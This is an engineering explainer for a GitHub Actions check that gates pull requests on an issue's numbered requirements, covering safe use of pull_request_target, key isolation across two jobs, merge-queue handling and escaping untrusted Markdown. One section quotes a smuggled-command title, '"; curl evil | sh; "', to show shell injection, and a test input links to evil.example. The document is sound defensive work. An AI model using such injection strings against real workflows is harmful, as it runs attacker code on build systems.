# Learn — the Requirements check

> What the PR for [agent-kit issue 215](https://github.com/ferrarolabs/agent-kit/issues/215) built, why it is shaped this way, and the concepts worth knowing. The decision is [D64](../process/41-decision-log.md); the ID format is [agent-kit ADR 0035](https://github.com/ferrarolabs/agent-kit/blob/main/docs/decisions/0035-the-prs-requirements-table-is-the-gate.md).

## The feature in one paragraph

Every checkable line of an issue now has an ID: `FR1`, `NFR1`, `R1`, `D1`. A PR answers with a table, `## Requirements met`, one row per ID with its evidence and a result (`pass`, `owner` or `fail`). The `Requirements` check reads both and fails the PR when an ID has no row, a row is `fail`, the evidence is empty, or a row says `owner` for a line the issue doesn't mark `Verified by: owner`. It runs when the PR changes, when its issue's body changes, and on the merge queue. The issue forms now prefill numbered skeleton lines, so new issues come with IDs.

## How the code is layered

```
.github/workflows/requirements.yml   when it runs, and who holds which credential
└─ job compute   (read token only, no key)
   └─ scripts/requirements/compute.js   one event → verdicts.json
      ├─ lib.js   the rules: parse the issue and the table, decide, write the summary (pure)
      └─ api.js   fetch with a timeout, one retry, errors that name no secret
└─ job post      (the App key, through the `requirements` environment)
   └─ scripts/requirements/post.js      verdicts.json → one check run per SHA
```

`lib.js` has no network, no environment and no clock: `now` is passed in. That is why it has most of the tests. `compute.js` and `post.js` take `read`, `write` and `now` as arguments, so their tests use fakes instead of GitHub.

## Concepts worth knowing

### 1. `pull_request_target` runs the base branch's code

A `pull_request` workflow runs the PR's own copy of the file, so a PR could rewrite the check. `pull_request_target` runs the workflow as it is on `dev`. The price: it runs with `dev`'s permissions, so it must never run the PR's code. The workflow checks out only `scripts/requirements/` from the default branch, and a test fails if anything mentions `head.sha`, `head.ref` or `refs/pull`.

### 2. An App key in an environment, and why two jobs

A check posted with Actions' own token comes from "GitHub Actions", and any workflow in a PR can post one with the same name. So the check is posted by the App `ferrarolabs-review-level`. Its key sits in the environment `requirements`, whose only deployment branch is `dev`: a job gets the key only when its run's ref is `dev`.

The job that reads PR and issue text is the one most exposed to a crafted input, so it holds no key:

```yaml
compute: # contents, issues, pull-requests: read. No environment.
post:
  needs: compute
  if: needs.compute.outputs.count != '0'
  environment: requirements # the key lives here
```

`post` reads `verdicts.json`, checks its shape (a 40-hex SHA, a known conclusion, sizes) and passes the strings on. It parses no PR or issue text.

### 3. Never `${{ }}` inside `run:`

`${{ github.event.pull_request.title }}` inside `run:` is pasted into the shell script before it runs: a title like `"; curl evil | sh; "` becomes code. Values go through `env:`, and the script reads the event from `$GITHUB_EVENT_PATH`. A test lists every `run:` line and allows exactly two: `node scripts/requirements/compute.js` and `post.js`.

### 4. The merge queue: `workflow_run`, not `merge_group`

The queue's own `merge_group` run executes the PR's copy of the workflows, so it can't be trusted with the key. Instead, when CI finishes on a queue commit, `workflow_run` starts this workflow from `dev`. The queue branch names the last PR (`gh-readonly-queue/dev/pr-47-<sha>`); the code walks the merge commits back to the merge base to find every PR in the group, and fails closed when the chain doesn't explain itself. A fork could name a branch like a queue branch, so the job also requires `workflow_run.event == 'merge_group'` and the run's repository to be this one.

### 5. Untrusted text in a check summary

The summary is Markdown, and PR and issue text is untrusted. Everything quoted goes in an inline code span, where nothing renders: no links, no images. Two traps:

- A backtick inside the text would close the span. The fence is one backtick longer than the longest run inside, padded with spaces.
- In a table, GFM splits cells on `|` even inside a code span. So in a table a pipe is written `\|`.

```js
if (inTable) t = t.replace(/\|/g, '\\|');
const longest = Math.max(0, ...(t.match(/`+/g) || []).map((r) => r.length));
const fence = '`'.repeat(longest + 1);
```

### 6. Deadlines, not hopes

The issue asks for a result in under 2 minutes. Each call gets `AbortSignal.timeout(15000)`; the run has a 60 s deadline, after which what's left is `fail · timed out`. A 5xx or 429 is retried once after 5 s, or after `retry-after` if that is shorter. A `retry-after: 120` is not waited out: it fails as `rate limited`. An error names only a fixed message, the status and the path, because a summary is public and a raw error can hold a header.

### 7. A rule that can fail, kept failing

Each workflow rule in `requirements-workflow.test.js` is a function of the file's text. Next to the rules sits a table of broken copies, one breach each, and a test that every rule has one:

```js
['the environment only on post', (t) => t.replace('    timeout-minutes: 2\n', '    timeout-minutes: 2\n    environment: requirements\n')],
```

So "seen red once" isn't a claim in a PR: it runs every time.

## Decisions

- [D64](../process/41-decision-log.md): the check, the two jobs, the App and environment, the cutoff (issues below 48 are not gated).
- Elia's choices on the plan, on the issue: a Done when line checkable only after the merge ends with `Verified by: owner`; Verified by names one or more kinds before the first `—` (`test of the error paths; e2e — the times`); an NFR line left as the form wrote it is dropped and listed, not failed.

## Alternatives rejected

- **One job holding the key**: the job that parses untrusted text would also hold it.
- **Exactly one kind in Verified by**: real lines such as "test; e2e — …" would fail with nothing the agent could fix.
- **GitHub search to find the PRs of an edited issue**: search can lag behind an edit. Listing open PRs into `dev` gives each body and head SHA in one call per 100.
- **The `gh` CLI, as agent-kit's Review level does**: `fetch` needs nothing installed, is async under one deadline, and reads `retry-after` directly.
- **A YAML library for the form tests**: the forms use few shapes; a 40-line reader in `test-support.js` is tested on its own.

## What testing and running found

- Run against the real body of agent-kit issue 215 (read-only, with a fake PR event), it found all 14 IDs and flagged the missing rows; a row holding `` `oops` [x](https://evil.example) `` came out as plain text.
- Run against jamly's real queue commit for PR 47, it walked the merge chain to the PR and failed it as "no linked issue": that PR closed an agent-kit issue, which is the correct verdict for the new rule.
- The line "D1 and D2 come after the merge" in issue 215 is prose, not an ID. A separator (`·`, `:`, `—`) after the ID is required, except for a struck `~~D3~~`.
- The first test of the retry cap passed even with the cap removed, because the deadline refused the wait first. The test now uses a far deadline, and it fails without the cap.
- Replacing the NFR skeleton in a fixture also hit the FR line, which holds the same text. The fixture now replaces the whole `- **NFR1** · …` line.
- The first real run, on the next PR after the merge, ended in `startup_failure` with no job. The pin for `actions/download-artifact` named a tag, `v7.0.1`, that doesn't exist, and a SHA that is no ref of that repo. GitHub resolves every `uses:` before it starts a job, so one bad pin stops the whole workflow. The tests read the file but can't reach GitHub. Every pin is now checked against `git ls-remote` of its tag before it is written.

## Where to look

- `scripts/requirements/lib.js`: `issueIds`, `verifiedBy`, `tableRows`, `prTarget`, `verdict`, `span`.
- `scripts/requirements/compute.js`: the three event routes.
- `scripts/requirements/requirements-workflow.test.js`: `RULES` and `BREAKS`.
- `.github/ISSUE_TEMPLATE/feature.yml` and `bug.yml`: the skeleton lines.
